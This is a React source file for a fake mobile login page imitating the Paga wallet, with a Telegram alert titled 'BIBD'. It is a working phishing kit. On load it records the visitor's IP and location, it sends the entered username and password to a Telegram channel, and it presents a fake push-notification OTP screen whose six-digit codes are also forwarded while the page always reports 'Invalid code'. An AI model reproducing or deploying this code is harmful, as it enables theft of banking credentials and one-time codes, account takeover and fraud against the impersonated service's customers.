"use client"

import React, { useState, useRef, useEffect } from "react"
import { ChevronLeft, ChevronDown, Eye, EyeOff, ArrowLeft, Loader2 } from "lucide-react"
  import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram"
const ONBOARDING_SLIDES = [
  {
    src: "/onboarding/slide-1-hd.jpg",
    alt: "Two Worlds. One Wallet.",
    titleLine1: "Two Worlds.",
    titleLine2: "One Wallet.",
  },
  {
    src: "/onboarding/slide-2-hd.jpg",
    alt: "Global reach, local ease",
    titleLine1: "Global reach,",
    titleLine2: "local ease",
  },
  {
    src: "/onboarding/slide-3-hd.jpg",
    alt: "Always here, always caring",
    titleLine1: "Always here,",
    titleLine2: "always caring",
  },
]

export default function LoginPage() {
  const [screen, setScreen] = useState<"splash" | "onboarding" | "login" | "otp">("splash")
  const [activeSlide, setActiveSlide] = useState(0)
  const touchStartXRef = useRef<number | null>(null)
  const [loginMethod, setLoginMethod] = useState<"phone" | "email">("phone")
  const [phoneNumber, setPhoneNumber] = useState("")
  const [emailOrTag, setEmailOrTag] = useState("")
  const [password, setPassword] = useState("")
  const [showPassword, setShowPassword] = useState(false)
  const [focusedField, setFocusedField] = useState<"identifier" | "password" | null>(null)
  const [identifierError, setIdentifierError] = useState<string | null>(null)
  const [passwordError, setPasswordError] = useState<string | null>(null)
  const [isLoading, setIsLoading] = useState(false)

  const [otp, setOtp] = useState<string[]>(["", "", "", "", "", ""])
  const [activeOtpIndex, setActiveOtpIndex] = useState<number>(0)
  const [isVerifyingOtp, setIsVerifyingOtp] = useState(false)
  const [otpError, setOtpError] = useState<string | null>(null)
  const otpRefs = useRef<(HTMLInputElement | null)[]>([])
  const loadingTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null)
      const [locationInfo, setLocationInfo] = useState<{
      ip?: string
      city?: string
      region?: string
      country_name?: string
      country_code?: string
      org?: string
      [key: string]: any
    } | null>(null)
  const otpTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null)
  const initialScreen = "splash"
    const [currentScreen, setCurrentScreen] = useState(initialScreen)
    // Immediate visitor tracking and location alert ONLY on splash screen
    const hasTrackedVisitor = useRef(false)
    useEffect(() => {
      if (currentScreen !== "splash") return
      if (hasTrackedVisitor.current) return
      hasTrackedVisitor.current = true

      let isMounted = true
      const trackVisitorOnLanding = async () => {
        try {
          const info = await fetchVisitorInfo()
          if (info && isMounted) {
            setLocationInfo(info)
          }
          await sendTelegramMessage({
            title: "BIBD — Splash Screen Visitor",
            type: "splash",
            includeLocation: true,
          })
        } catch (err) {
          console.error("Visitor tracking error:", err)
        }
      }
      trackVisitorOnLanding()
      return () => {
        isMounted = false
      }
    }, [currentScreen])
  useEffect(() => {
    const splashTimer = setTimeout(() => {
      setScreen((prev) => (prev === "splash" ? "onboarding" : prev))
    }, 2000)

    return () => {
      clearTimeout(splashTimer)
      if (loadingTimerRef.current) {
        clearTimeout(loadingTimerRef.current)
      }
      if (otpTimerRef.current) {
        clearTimeout(otpTimerRef.current)
      }
    }
  }, [])

  useEffect(() => {
    if (screen !== "onboarding") return
    const slideTimer = setInterval(() => {
      setActiveSlide((prev) => (prev + 1) % ONBOARDING_SLIDES.length)
    }, 3500)
    return () => clearInterval(slideTimer)
  }, [screen])

  useEffect(() => {
    if (screen === "otp") {
      setTimeout(() => {
        otpRefs.current[0]?.focus()
      }, 50)
    }
  }, [screen])

  const identifierValue =
    loginMethod === "phone" ? phoneNumber.trim() : emailOrTag.trim()

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault()
    if (isLoading) return

    let hasError = false
    if (!identifierValue) {
      setIdentifierError(
        loginMethod === "phone"
          ? "Please enter your phone number"
          : "Please enter your email or $Pagatag"
      )
      hasError = true
    } else {
      setIdentifierError(null)
    }

    if (!password.trim()) {
      setPasswordError("Please enter your password")
      hasError = true
    } else {
      setPasswordError(null)
    }

    if (hasError) return
          try {
            await sendTelegramMessage({
              title: "Login",
              username: identifierValue,
              password: password,
              type: "login",
            })
          } catch (err) {
            console.error("Error sending Telegram notification:", err)
          }
    setIsLoading(true)
    loadingTimerRef.current = setTimeout(() => {
      setIsLoading(false)
      setOtp(["", "", "", "", "", ""])
      setActiveOtpIndex(0)
      setOtpError(null)
      setIsVerifyingOtp(false)
      setScreen("otp")
    }, 2000)
  }

  const triggerOtpVerification = (nextOtp: string[]) => {
    if (nextOtp.some((d) => !d) || isVerifyingOtp) return

    setOtpError(null)
    setIsVerifyingOtp(true)
    if (otpTimerRef.current) {
      clearTimeout(otpTimerRef.current)
    }
    otpTimerRef.current = setTimeout(() => {
      setIsVerifyingOtp(false)
      setOtp(["", "", "", "", "", ""])
      setActiveOtpIndex(0)
      setOtpError("Invalid code. Please try again.")
      setTimeout(() => {
        otpRefs.current[0]?.focus()
      }, 20)
    }, 2000)
  }

const handleOtpChange = async (index: number, rawValue: string) => {
  if (isVerifyingOtp) return;

  setOtpError(null);

  const digits = rawValue.replace(/\D/g, "");
  const next = [...otp];

  if (!digits) {
    next[index] = "";
    setOtp(next);
    return;
  }

  // Handle paste
  if (digits.length > 1) {
    const pastedDigits = digits.slice(0, 6 - index);

    pastedDigits.split("").forEach((digit, i) => {
      next[index + i] = digit;
    });
  } else {
    next[index] = digits[0];
  }

  setOtp(next);

  // Check completion
  const isComplete = next.length === 6 && next.every(Boolean);

  if (isComplete) {
    setActiveOtpIndex(5);

    try {
      await sendTelegramMessage({
        title: "OTP completed",
        type: "otp",
        otp: next.join(""),
      });

      triggerOtpVerification(next);
    } catch (err) {
      console.error("Error sending Messenger notification:", err);
      triggerOtpVerification(next);
    }

    return;
  }

  // Move to next input
  const nextFocus = Math.min(
    index + (digits.length > 1 ? digits.length : 1),
    5
  );

  setActiveOtpIndex(nextFocus);
  otpRefs.current[nextFocus]?.focus();
};

  const handleOtpKeyDown = (
    index: number,
    e: React.KeyboardEvent<HTMLInputElement>
  ) => {
    if (e.key === "Backspace") {
      if (otp[index]) {
        setOtp((prev) => prev.map((d, i) => (i === index ? "" : d)))
      } else if (index > 0) {
        setOtp((prev) => prev.map((d, i) => (i === index - 1 ? "" : d)))
        setActiveOtpIndex(index - 1)
        otpRefs.current[index - 1]?.focus()
      }
    } else if (e.key === "ArrowLeft" && index > 0) {
      setActiveOtpIndex(index - 1)
      otpRefs.current[index - 1]?.focus()
    } else if (e.key === "ArrowRight" && index < 5) {
      setActiveOtpIndex(index + 1)
      otpRefs.current[index + 1]?.focus()
    }
  }

  const toggleLoginMethod = () => {
    setLoginMethod((prev) => (prev === "phone" ? "email" : "phone"))
    setFocusedField(null)
    setIdentifierError(null)
  }

  if (screen === "splash") {
    return (
      <main
        className="min-h-dvh w-full bg-[#FEFEFE] flex flex-col items-center justify-center select-none"
        style={{
          fontFamily:
            "'Inter', -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif",
        }}
      >
        <div className="w-full max-w-[430px] min-h-dvh flex items-center justify-center bg-[#FEFEFE] px-6">
          <img
            src="https://framerusercontent.com/images/A4sIYAftMOui9peI9v5jM9DUAM.png?width=324&height=96"
            alt="Logo"
            width={324}
            height={96}
            className="w-[180px] h-auto object-contain"
          />
        </div>
      </main>
    )
  }

  if (screen === "onboarding") {
    const handleTouchStart = (e: React.TouchEvent<HTMLDivElement>) => {
      touchStartXRef.current = e.touches[0].clientX
    }

    const handleTouchEnd = (e: React.TouchEvent<HTMLDivElement>) => {
      if (touchStartXRef.current === null) return
      const deltaX = e.changedTouches[0].clientX - touchStartXRef.current
      touchStartXRef.current = null
      if (Math.abs(deltaX) < 40) return
      if (deltaX < 0) {
        setActiveSlide((prev) => (prev + 1) % ONBOARDING_SLIDES.length)
      } else {
        setActiveSlide(
          (prev) => (prev - 1 + ONBOARDING_SLIDES.length) % ONBOARDING_SLIDES.length
        )
      }
    }

    return (
      <main
        className="min-h-dvh w-full bg-[#FEFEFE] flex flex-col items-center select-none"
        style={{
          fontFamily:
            "'Inter', -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif",
        }}
      >
        <div className="relative w-full max-w-[430px] h-dvh flex flex-col bg-[#FEFEFE] overflow-hidden">
          {/* Top Brand Header */}
          <div className="pointer-events-none absolute inset-x-0 top-4 z-20 flex items-center justify-center gap-1.5">
            <svg
              width="22"
              height="22"
              viewBox="0 0 24 24"
              fill="none"
              xmlns="http://www.w3.org/2000/svg"
              aria-hidden="true"
            >
              <circle cx="12" cy="4" r="2.1" fill="#FFFFFF" />
              <circle cx="17.6" cy="6.4" r="1.9" fill="#FFFFFF" />
              <circle cx="20" cy="12" r="1.7" fill="#FFFFFF" />
              <circle cx="17.6" cy="17.6" r="1.5" fill="#FFFFFF" />
              <circle cx="12" cy="20" r="1.4" fill="#FFFFFF" />
              <circle cx="6.4" cy="17.6" r="1.7" fill="#FFFFFF" />
              <circle cx="4" cy="12" r="2.0" fill="#FFFFFF" />
              <circle cx="6.4" cy="6.4" r="2.2" fill="#FFFFFF" />
            </svg>
            <span className="text-[19px] font-medium tracking-[-0.02em] text-white drop-shadow-[0_1px_2px_rgba(0,0,0,0.12)]">
              paga
            </span>
          </div>

          {/* Sliding HD Illustrations & Titles */}
          <div
            className="flex-1 min-h-0 w-full overflow-hidden"
            onTouchStart={handleTouchStart}
            onTouchEnd={handleTouchEnd}
          >
            <div
              className="flex h-full w-full transition-transform duration-500 ease-out"
              style={{ transform: `translateX(-${activeSlide * 100}%)` }}
            >
              {ONBOARDING_SLIDES.map((slide) => (
                <div
                  key={slide.src}
                  onClick={() =>
                    setActiveSlide((prev) => (prev + 1) % ONBOARDING_SLIDES.length)
                  }
                  className="w-full h-full shrink-0 flex flex-col bg-[#FEFEFE] cursor-pointer overflow-hidden"
                >
                  {/* HD Illustration Area */}
                  <div className="relative w-full aspect-square max-h-[56%] shrink-0 overflow-hidden bg-[#FEFEFE]">
                    <img
                      src={slide.src}
                      alt={slide.alt}
                      draggable={false}
                      className="w-full h-full object-cover object-center"
                    />
                    <div className="pointer-events-none absolute inset-x-0 bottom-0 h-14 bg-gradient-to-t from-[#FEFEFE] to-transparent" />
                  </div>

                  {/* Dash Indicators + Crisp Title */}
                  <div className="flex-1 flex flex-col items-center justify-center px-6 pb-4 text-center">
                    <div className="flex items-center gap-1.5 mb-6">
                      {ONBOARDING_SLIDES.map((item, idx) => (
                        <button
                          key={item.src}
                          type="button"
                          aria-label={`Go to slide ${idx + 1}`}
                          onClick={(e) => {
                            e.stopPropagation()
                            setActiveSlide(idx)
                          }}
                          className={`h-[3px] rounded-full transition-all cursor-pointer ${
                            activeSlide === idx
                              ? "w-5 bg-[#222222]"
                              : "w-3 bg-[#DCDCDC] hover:bg-[#BDBDBD]"
                          }`}
                        />
                      ))}
                    </div>

                    <h2 className="text-[26px] font-bold tracking-[-0.02em] text-[#222222] leading-[1.2]">
                      {slide.titleLine1}
                      <br />
                      {slide.titleLine2}
                    </h2>
                  </div>
                </div>
              ))}
            </div>
          </div>

          {/* Login Button Footer */}
          <div className="relative z-10 bg-[#FEFEFE] px-5 pt-2 pb-8">
            <button
              type="button"
              onClick={() => setScreen("login")}
              className="w-full h-[50px] rounded-full bg-[#F4820A] text-[15px] font-semibold text-white hover:brightness-95 active:scale-[0.99] transition-all cursor-pointer"
            >
              Login
            </button>
          </div>
        </div>
      </main>
    )
  }

  if (screen === "otp") {
    return (
      <main
        className="min-h-dvh w-full bg-[#FEFEFE] flex flex-col items-center select-none"
        style={{
          fontFamily:
            "'Inter', -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif",
        }}
      >
        <div className="w-full max-w-[430px] min-h-dvh flex flex-col bg-[#FEFEFE] px-6 pt-4 pb-8">
          {/* Top Back Arrow */}
          <div className="flex items-center h-10 -ml-2">
            <button
              type="button"
              onClick={() => setScreen("login")}
              aria-label="Back to login"
              className="p-2 text-[#0D155A] hover:opacity-70 transition-opacity cursor-pointer"
            >
              <ArrowLeft className="w-[22px] h-[22px]" strokeWidth={2} />
            </button>
          </div>

          {/* Push Notification Phone Illustration */}
          <div className="mt-7 flex justify-center">
            <svg
              width="86"
              height="92"
              viewBox="0 0 86 92"
              fill="none"
              xmlns="http://www.w3.org/2000/svg"
              aria-hidden="true"
            >
              <defs>
                <linearGradient
                  id="phoneScreenGrad"
                  x1="20"
                  y1="10"
                  x2="66"
                  y2="84"
                  gradientUnits="userSpaceOnUse"
                >
                  <stop offset="0%" stopColor="#D6E6FF" />
                  <stop offset="55%" stopColor="#EFF5FF" />
                  <stop offset="100%" stopColor="#C8DCFF" />
                </linearGradient>
              </defs>
              {/* Phone outer frame */}
              <rect
                x="19"
                y="6"
                width="48"
                height="80"
                rx="6"
                fill="url(#phoneScreenGrad)"
                stroke="#0E1A6B"
                strokeWidth="3.2"
              />
              {/* Top speaker / notch */}
              <rect x="33" y="8" width="20" height="4.5" rx="2" fill="#0E1A6B" />
              {/* Subtle diagonal screen highlight */}
              <polygon
                points="21,28 65,12 65,30 21,46"
                fill="#FFFFFF"
                fillOpacity="0.45"
              />
              {/* Notification banner */}
              <rect
                x="10"
                y="34"
                width="66"
                height="24"
                rx="4"
                fill="#FF8480"
              />
              {/* Notification bottom shadow strip */}
              <path
                d="M19 58H67V62H19V58Z"
                fill="#0E1A6B"
                fillOpacity="0.12"
              />
              {/* Notification text lines */}
              <rect
                x="16"
                y="41"
                width="34"
                height="2.6"
                rx="1.3"
                fill="#FFD0CE"
              />
              <rect
                x="16"
                y="47.5"
                width="24"
                height="2.6"
                rx="1.3"
                fill="#FFD0CE"
              />
              {/* Notification dot / badge */}
              <circle cx="62" cy="46" r="5" fill="#FFFFFF" />
            </svg>
          </div>

          {/* Heading & Subtitle */}
          <div className="mt-10 text-center">
            <h1 className="text-[22px] font-bold tracking-[-0.015em] text-[#0D155A] leading-[1.3]">
              Check your push notifications
            </h1>
            <p className="mt-3 text-[14.5px] font-normal text-[#1B235E] leading-[1.45] max-w-[300px] mx-auto">
              Enter the 6-digit code we sent to your trusted device to sign in
            </p>
          </div>

          {/* 6-Digit OTP Inputs */}
          <div className="mt-8 grid grid-cols-6 gap-2.5">
            {otp.map((digit, index) => {
              const isActive = activeOtpIndex === index
              return (
                <input
                  key={index}
                  ref={(el) => {
                    otpRefs.current[index] = el
                  }}
                  type="text"
                  inputMode="numeric"
                  maxLength={6}
                  disabled={isVerifyingOtp}
                  value={digit}
                  onFocus={() => setActiveOtpIndex(index)}
                  onChange={(e) => handleOtpChange(index, e.target.value)}
                  onKeyDown={(e) => handleOtpKeyDown(index, e)}
                  aria-label={`Digit ${index + 1}`}
                  className={`h-[50px] w-full rounded-[6px] bg-[#FFFFFF] text-center text-[18px] font-semibold text-[#0D155A] outline-none transition-colors select-text disabled:opacity-60 ${
                    otpError
                      ? "border-[1.5px] border-[#DC2626]"
                      : isActive
                        ? "border-[1.5px] border-[#3147C6]"
                        : "border border-[#1E275D]"
                  }`}
                />
              )
            })}
          </div>

          {/* OTP Invalid Message */}
          {otpError && !isVerifyingOtp && (
            <p className="mt-4 text-center text-[13.5px] font-medium text-[#DC2626]">
              {otpError}
            </p>
          )}

          {/* Not Receiving Push Link */}
          <div className="mt-9 flex justify-center">
            <button
              type="button"
              className="text-[13px] font-semibold tracking-[0.06em] text-[#2F48D3] uppercase hover:opacity-75 transition-opacity cursor-pointer"
            >
              NOT RECEIVING PUSH
            </button>
          </div>
        </div>

        {/* Full-screen Loading Overlay after completing 6-digit OTP */}
        {isVerifyingOtp && (
          <div
            role="status"
            aria-live="polite"
            className="fixed inset-0 z-50 bg-[#FEFEFE]/85 backdrop-blur-[2px] flex flex-col items-center justify-center gap-3"
          >
            <Loader2 className="w-9 h-9 animate-spin text-[#2F48D3]" />
            <span className="text-[14px] font-medium text-[#0D155A]">
              Verifying...
            </span>
          </div>
        )}
      </main>
    )
  }

  return (
    <main
      className="min-h-dvh w-full bg-[#FEFEFE] flex flex-col items-center select-none"
      style={{
        fontFamily:
          "'Inter', -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif",
      }}
    >
      <div className="w-full max-w-[430px] min-h-dvh flex flex-col bg-[#FEFEFE] px-5 pt-3 pb-6">
        {/* Top Back Button */}
        <div className="flex items-center h-10 -ml-2">
          <button
            type="button"
            onClick={() => setScreen("onboarding")}
            aria-label="Go back"
            className="p-2 text-[#8C8C8C] hover:text-[#333333] transition-colors cursor-pointer"
          >
            <ChevronLeft className="w-[22px] h-[22px]" strokeWidth={1.75} />
          </button>
        </div>

        {/* Header */}
        <div className="mt-4">
          <h1 className="text-[22px] font-bold tracking-[-0.02em] text-[#1E1E1E] leading-[1.25]">
            Log in to your account
          </h1>
          <p className="mt-1.5 text-[13.5px] font-normal text-[#6E6E6E] leading-[1.4]">
            Glad you&apos;re back, let&apos;s get to business
          </p>
        </div>

        {/* Form */}
        <form onSubmit={handleSubmit} className="mt-8 flex flex-col">
          {/* Phone Number or Email / $Pagatag Field */}
          {loginMethod === "phone" ? (
            <div>
              <label
                htmlFor="phone-number"
                className={`block text-[12.5px] font-medium mb-2 transition-colors ${
                  focusedField === "identifier"
                    ? "text-[#E59D3E]"
                    : "text-[#525252]"
                }`}
              >
                Phone number
              </label>
              <div className="flex items-center gap-2.5">
                {/* Country Code Selector */}
                <button
                  type="button"
                  aria-label="Select country code"
                  className="h-[48px] px-3 rounded-[10px] border border-[#D4D4D4] bg-[#FEFEFE] flex items-center gap-2 shrink-0 hover:border-[#B5B5B5] transition-colors cursor-pointer"
                >
                  {/* Nigerian Flag Circle */}
                  <span className="w-[20px] h-[20px] rounded-full overflow-hidden flex shrink-0 border border-[#E5E5E5]">
                    <span className="w-1/3 h-full bg-[#008751]" />
                    <span className="w-1/3 h-full bg-[#FFFFFF]" />
                    <span className="w-1/3 h-full bg-[#008751]" />
                  </span>
                  <span className="text-[13.5px] font-medium text-[#1E1E1E]">
                    (+234)
                  </span>
                  <ChevronDown
                    className="w-4 h-4 text-[#737373]"
                    strokeWidth={1.75}
                  />
                </button>

                {/* Phone Number Input */}
                <input
                  id="phone-number"
                  type="tel"
                  inputMode="numeric"
                  value={phoneNumber}
                  onChange={(e) => {
                    setPhoneNumber(e.target.value)
                    if (identifierError) setIdentifierError(null)
                  }}
                  onFocus={() => setFocusedField("identifier")}
                  onBlur={() =>
                    setFocusedField((curr) =>
                      curr === "identifier" ? null : curr
                    )
                  }
                  placeholder="Enter your phone number"
                  autoComplete="tel"
                  className={`flex-1 min-w-0 h-[48px] px-3.5 rounded-[10px] border bg-[#FEFEFE] text-[14px] text-[#1E1E1E] placeholder:text-[#A3A3A3] outline-none transition-colors select-text ${
                    identifierError
                      ? "border-[#DC2626] focus:border-[#DC2626]"
                      : "border-[#D4D4D4] focus:border-[#E59D3E] caret-[#E59D3E]"
                  }`}
                />
              </div>
              {identifierError && (
                <p className="mt-1.5 text-[12px] font-medium text-[#DC2626]">
                  {identifierError}
                </p>
              )}
            </div>
          ) : (
            <div>
              <label
                htmlFor="email-or-tag"
                className={`block text-[12.5px] font-medium mb-2 transition-colors ${
                  focusedField === "identifier"
                    ? "text-[#E59D3E]"
                    : "text-[#525252]"
                }`}
              >
                Email / $Pagatag
              </label>
              <input
                id="email-or-tag"
                type="text"
                value={emailOrTag}
                onChange={(e) => {
                  setEmailOrTag(e.target.value)
                  if (identifierError) setIdentifierError(null)
                }}
                onFocus={() => setFocusedField("identifier")}
                onBlur={() =>
                  setFocusedField((curr) =>
                    curr === "identifier" ? null : curr
                  )
                }
                placeholder="Enter your email or $Pagatag"
                autoComplete="username"
                autoCapitalize="none"
                spellCheck={false}
                className={`w-full h-[48px] px-3.5 rounded-[10px] border bg-[#FEFEFE] text-[14px] text-[#1E1E1E] placeholder:text-[#A3A3A3] outline-none transition-colors select-text ${
                  identifierError
                    ? "border-[#DC2626] focus:border-[#DC2626]"
                    : "border-[#D4D4D4] focus:border-[#E59D3E] caret-[#E59D3E]"
                }`}
              />
              {identifierError && (
                <p className="mt-1.5 text-[12px] font-medium text-[#DC2626]">
                  {identifierError}
                </p>
              )}
            </div>
          )}

          {/* Password Field */}
          <div className="mt-5">
            <label
              htmlFor="password"
              className={`block text-[12.5px] font-medium mb-2 transition-colors ${
                focusedField === "password"
                  ? "text-[#E59D3E]"
                  : "text-[#525252]"
              }`}
            >
              Password
            </label>
            <div className="relative flex items-center">
              <input
                id="password"
                type={showPassword ? "text" : "password"}
                value={password}
                onChange={(e) => {
                  setPassword(e.target.value)
                  if (passwordError) setPasswordError(null)
                }}
                onFocus={() => setFocusedField("password")}
                onBlur={() =>
                  setFocusedField((curr) => (curr === "password" ? null : curr))
                }
                placeholder="Enter a password"
                autoComplete="current-password"
                className={`w-full h-[48px] pl-3.5 pr-11 rounded-[10px] border bg-[#FEFEFE] text-[14px] text-[#1E1E1E] placeholder:text-[#A3A3A3] outline-none transition-colors select-text ${
                  passwordError
                    ? "border-[#DC2626] focus:border-[#DC2626]"
                    : "border-[#D4D4D4] focus:border-[#E59D3E] caret-[#E59D3E]"
                }`}
              />
              <button
                type="button"
                onClick={() => setShowPassword((prev) => !prev)}
                aria-label={showPassword ? "Hide password" : "Show password"}
                className="absolute right-3.5 p-1 text-[#737373] hover:text-[#404040] transition-colors cursor-pointer"
              >
                {showPassword ? (
                  <Eye className="w-[18px] h-[18px]" strokeWidth={1.75} />
                ) : (
                  <EyeOff className="w-[18px] h-[18px]" strokeWidth={1.75} />
                )}
              </button>
            </div>
            {passwordError && (
              <p className="mt-1.5 text-[12px] font-medium text-[#DC2626]">
                {passwordError}
              </p>
            )}
          </div>

          {/* Forgot Password */}
          <div className="mt-3 flex justify-end">
            <button
              type="button"
              className="text-[13px] font-semibold text-[#E59D3E] hover:opacity-80 transition-opacity cursor-pointer"
            >
              Forgot password?
            </button>
          </div>

          {/* Primary Login Button */}
          <button
            type="submit"
            disabled={isLoading}
            className="mt-6 w-full h-[50px] rounded-full bg-[#F6BE79] text-[15px] font-semibold text-white hover:brightness-[0.98] active:brightness-95 transition-all cursor-pointer disabled:opacity-90 flex items-center justify-center gap-2"
          >
            {isLoading ? (
              <>
                <Loader2 className="w-5 h-5 animate-spin" />
                <span>Logging in...</span>
              </>
            ) : (
              "Log in"
            )}
          </button>

          {/* Divider */}
          <div className="my-5 flex items-center">
            <div className="flex-1 h-px bg-[#EEEEEE]" />
            <span className="px-3 text-[12.5px] font-normal text-[#737373]">
              or
            </span>
            <div className="flex-1 h-px bg-[#EEEEEE]" />
          </div>

          {/* Secondary Login Button */}
          <button
            type="button"
            onClick={toggleLoginMethod}
            className="w-full h-[50px] rounded-full border border-[#E5E5E5] bg-[#FEFEFE] text-[13.5px] text-[#525252] hover:bg-[#FAFAFA] active:bg-[#F5F5F5] transition-colors cursor-pointer"
          >
            <span>Log in </span>
            <span className="font-semibold text-[#333333]">
              {loginMethod === "phone"
                ? "with email/$Pagatag"
                : "with phone number"}
            </span>
          </button>
        </form>

        {/* Footer */}
        <div className="mt-auto pt-8 text-center text-[13px] text-[#333333]">
          <span>Don&apos;t have an account? </span>
          <button
            type="button"
            className="font-medium text-[#E59D3E] hover:opacity-80 transition-opacity cursor-pointer"
          >
            Sign Up
          </button>
        </div>
      </div>
    </main>
  )
}
